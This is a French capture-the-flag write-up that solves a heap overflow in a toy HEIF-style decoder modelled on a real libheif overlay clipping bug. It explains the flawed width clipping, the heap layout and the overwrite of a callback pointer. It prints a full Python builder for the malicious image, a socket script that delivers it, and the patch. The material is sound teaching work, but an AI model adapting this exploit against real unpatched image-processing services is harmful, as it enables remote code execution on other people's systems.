# Write-up — HEIF Heist

> Solution complète. À ne lire qu'après avoir essayé.
> Indices progressifs : [`../docs/05-hints.md`](../docs/05-hints.md).

## 0. TL;DR

```sh
make
./solve.sh
# [*] win_postprocess = 0x4053a0
# [+] GCDxGLORY{h34p_0v3rfl0w_1n_h31f_10v1_0v3rly}
```

Le fichier malveillant fait 8328 octets. Il place un overlay 160×8 à
`dx = -11` avec un alpha opaque, ce qui écrit 33 octets après le canvas et
remplace `ctx->postprocess` par `win_postprocess`.

---

## 1. Reconnaissance

On dispose de `dist/heifd` (non-PIE) et de `dist/mhif.h`.

```sh
$ file heifd
heifd: ELF 64-bit LSB executable, x86-64, ... not stripped

$ ./heifd --version
heifd (heif-heist challenge) 1.0
win_postprocess = 0x4053a0
```

Le binaire expose directement l'adresse de la cible : pas besoin de fuite.
On note aussi :

```sh
$ nm -n heifd | grep -E 'win_postprocess|noop_postprocess'
00000000004053a0 T win_postprocess
0000000000405350 T noop_postprocess
```

Un fichier bénin permet de valider le pipeline :

```sh
$ python3 tools/mhifgen.py sample s.mhif
$ ./heifd --file s.mhif s.pam
wrote s.pam (24x16, 3 channels)
$ head -c 60 s.pam
P7
WIDTH 24
HEIGHT 16
DEPTH 3
...
```

Le service, lui, parle un protocole binaire sur stdin/stdout :
`u32 longueur | MHIF`, puis `u32 statut | u32 longueur | PAM`.

## 2. Analyse du bug

`src/overlay.c` (et le vrai `libheif`) normalise l'origine avant de
clipper la largeur :

```c
if (dx < 0) { in_x0 = -dx; out_x0 = 0; in_w -= in_x0; }

if ((uint32_t)dx + in_w > out_w)     /* -11 + 149 == 138 > 128 */
  in_w = out_w - (uint32_t)dx;       /* 128 - (-11) == 139      */
```

Pour `dx = -11`, `Wov = 160`, `out_w = 128` :

| Étape | `in_w` |
| --- | --- |
| initial | 160 |
| `in_w -= in_x0` | 149 |
| clip fautif | **139** (= `out_w + |dx|`) |

La boucle alpha écrit ensuite `out_x0 + x` pour `x ∈ [11, 139)` :

```
colonnes destination = 11 … 138      (128 colonnes)
canvas               =  0 … 127
débordement          = 11 colonnes × 3 octets = 33 octets
```

Sur les lignes 0 à 6, les 11 colonnes excédentaires tombent dans la ligne
suivante du même buffer. Sur la ligne 7 (dernière), elles tombent après le
buffer.

Le chemin opaque (`blend = 0`) est sain : son `memcpy` copie
`(139 - 11) * 3 = 384` octets, soit exactement une ligne de canvas. Le
fichier doit donc utiliser `blend = 1` et fournir un plan alpha.

## 3. La victime

Dans `decode_mhif()` :

```c
base.data    = malloc(3072);   /* canvas          */
ctx          = malloc(48);     /* overlay_ctx     */
overlay.data = malloc(3840);
alpha        = malloc(1280);
```

Sous glibc :

```
chunk(3072) = 3088 octets  →  ctx à base + 3088
chunk(48)   = 64 octets    →  size = 0x41
```

`overlay_ctx` :

```c
typedef struct {
  uint32_t magic;                         /* +0  */
  uint32_t flags;                         /* +4  */
  void (*postprocess)(uint8_t *, size_t); /* +8  */
  char     label[32];                     /* +16 */
} overlay_ctx;                            /* 48 octets */
```

Donc, par rapport à `base` :

| Offset | Champ |
| --- | --- |
| 3072 | `prev_size` (chunk de `ctx`) |
| 3080 | `size` (`0x41`) |
| 3088 | `magic` |
| 3092 | `flags` |
| 3096 | `postprocess` |
| 3104 | `label[0]` |

Les 33 octets débordés couvrent `3072 … 3104` : tout ce qu'il faut.

Le décodeur appelle ensuite :

```c
NOINLINE static void ctx_run(overlay_ctx *ctx, uint8_t *data, size_t len)
{
  volatile overlay_ctx *vctx = ctx;
  if (vctx->magic == OVERLAY_CTX_MAGIC) {
    void (*fn)(uint8_t *, size_t) = vctx->postprocess;
    if (fn) fn(data, len);
  }
}
```

## 4. Les 33 octets

| `i` | Champ | Octets |
| --- | --- | --- |
| 0..7 | `prev_size` | `00` ×8 |
| 8..15 | `size` | `41 00` ×… (`0x41` LE) |
| 16..19 | `magic` | `4F 56 4C 59` (`OVLY`) |
| 20..23 | `flags` | `00` ×4 |
| 24..31 | `postprocess` | `win_postprocess` LE |
| 32 | `label[0]` | `00` |

Ils proviennent des pixels 139..149 de la dernière ligne de l'overlay
(`in_x0 + x` avec `x = 128 + i/3`), canal `i % 3`, avec `alpha = 255` pour
une copie exacte.

## 5. Construire le fichier à la main

Sans `tools/mhifgen.py`, en 40 lignes de Python :

```python
import struct

CANVAS_W, CANVAS_H, CH = 128, 8, 3
OV_W, OV_H = 160, 8
DX = -11
WIN = 0x4053a0            # ./heifd --version

# --- les 33 octets du débordement ---------------------------------
payload = bytearray(33)
payload[8:16]  = struct.pack("<Q", 0x41)          # chunk size de ctx
payload[16:20] = b"OVLY"                          # magic conservé
payload[24:32] = struct.pack("<Q", WIN)           # postprocess

overlay = bytearray(OV_W * OV_H * CH)
for i, value in enumerate(payload):
    pixel, channel = 139 + i // 3, i % 3
    overlay[(7 * OV_W + pixel) * CH + channel] = value

canvas = bytes(CANVAS_W * CANVAS_H * CH)
alpha  = bytes([255]) * (OV_W * OV_H)

# --- conteneur -----------------------------------------------------
HDR = struct.Struct("<4sHHII")
REC = struct.Struct("<HBBHHIIIIHHhhB7s")

base_off = HDR.size + 3 * REC.size                # 136
ov_off   = base_off + len(canvas)                 # 3208
al_off   = ov_off + len(overlay)                  # 7048

rec_iovl = REC.pack(1, 2, 0, CANVAS_W, CANVAS_H,
                    0, 0, 0, 0, 2, 3, DX, 0, 1, b"\0" * 7)
rec_base = REC.pack(2, 1, CH, CANVAS_W, CANVAS_H,
                    base_off, len(canvas), 0, 0, 0, 0, 0, 0, 0, b"\0" * 7)
rec_ov   = REC.pack(3, 1, CH, OV_W, OV_H,
                    ov_off, len(overlay), al_off, len(alpha),
                    0, 0, 0, 0, 0, b"\0" * 7)

data = (HDR.pack(b"MHIF", 1, 0, 3, 0) + rec_iovl + rec_base + rec_ov
        + canvas + bytes(overlay) + alpha)
assert len(data) == 8328
open("poc.mhif", "wb").write(data)
```

Vérification des offsets clés :

```python
assert data[6985:7018] == (
    bytes(8) + struct.pack("<Q", 0x41) + b"OVLY"
    + bytes(4) + struct.pack("<Q", WIN) + bytes(1))
```

## 6. Envoyer la requête

```python
import socket

s = socket.create_connection(("127.0.0.1", 1337))
s.sendall(struct.pack("<I", len(data)) + data)

status, length = struct.unpack("<II", s.recv(8))
pam = b""
while len(pam) < length:
    pam += s.recv(length - len(pam))

print(status, pam[:40])
print(pam[pam.find(b"GCDxGLORY{"):pam.find(b"GCDxGLORY{") + 60])
```

En local, sans réseau :

```sh
./build/heifd --serve < <(python3 -c "
import struct, sys
data = open('poc.mhif','rb').read()
sys.stdout.buffer.write(struct.pack('<I', len(data)) + data)")
```

ou simplement :

```sh
python3 exploit/exploit.py --local --verbose
```

## 7. Déroulé côté serveur

1. `mhif_parse()` valide le fichier ;
2. `malloc(3072)` → canvas, `malloc(48)` → `ctx` juste après ;
3. `overlay_images()` : `in_w = 139`, la dernière ligne écrit jusqu'à
   `base+3104` ;
4. `ctx` contient désormais `magic = "OVLY"`, `postprocess = win` ;
5. `ctx_run()` appelle `win_postprocess(canvas, 3072)` ;
6. `win_postprocess` lit `flag.txt` et copie le flag dans le canvas ;
7. le serveur renvoie le PAM, flag inclus.

```
[+] GCDxGLORY{h34p_0v3rfl0w_1n_h31f_10v1_0v3rly}
```

## 8. Vérifications

```sh
make test
```

* le fichier bénin se décode ;
* les fichiers malformés sont rejetés (23 cas) ;
* le modèle Python calcule 33 octets pour `dx = -11` ;
* le canary runtime mesure 9 octets pour `dx = -3` et 0 pour le build patché ;
* ASan signale le `heap-buffer-overflow` sur `poc.mhif` ;
* le build `-DPATCHED` décode le PoC **sans** exposer le flag.

## 9. Pourquoi le build patché résiste

La version corrigée calcule le recouvrement en `int64_t` **avant** de
normaliser :

```
in_w = min(Wov, out_w - dx) = min(160, 139) = 139
in_x0 = 11  →  in_w = 128
boucle x ∈ [11, 128)  →  colonnes 11 … 127
```

La dernière écriture tombe sur `base+3071`, soit le dernier octet du canvas.
`ctx` n'est jamais atteint : le flag n'apparaît pas.

## 10. Remarque sur le bug réel

Le challenge reproduit la logique de `HeifPixelImage::overlay()` de
`libheif`, corrigée par le commit
`85e21ad44eba931314337300a2376b8d28f085ae` (2025-05-05, sans CVE) et
seulement patchée par Debian via `DSA-6417-1` le 2026-08-08. La vidéo de
LiveOverflow et l'article Hacktron (dans `docs/sources/`) décrivent la
chaîne complète : upload d'image sur Discourse → ImageMagick → `libheif` →
heap overflow → RCE → SSO OpenAI.

Le challenge s'arrête au détournement de callback ; la suite (fuite,
écriture arbitraire, ROP) est laissée en exercice.
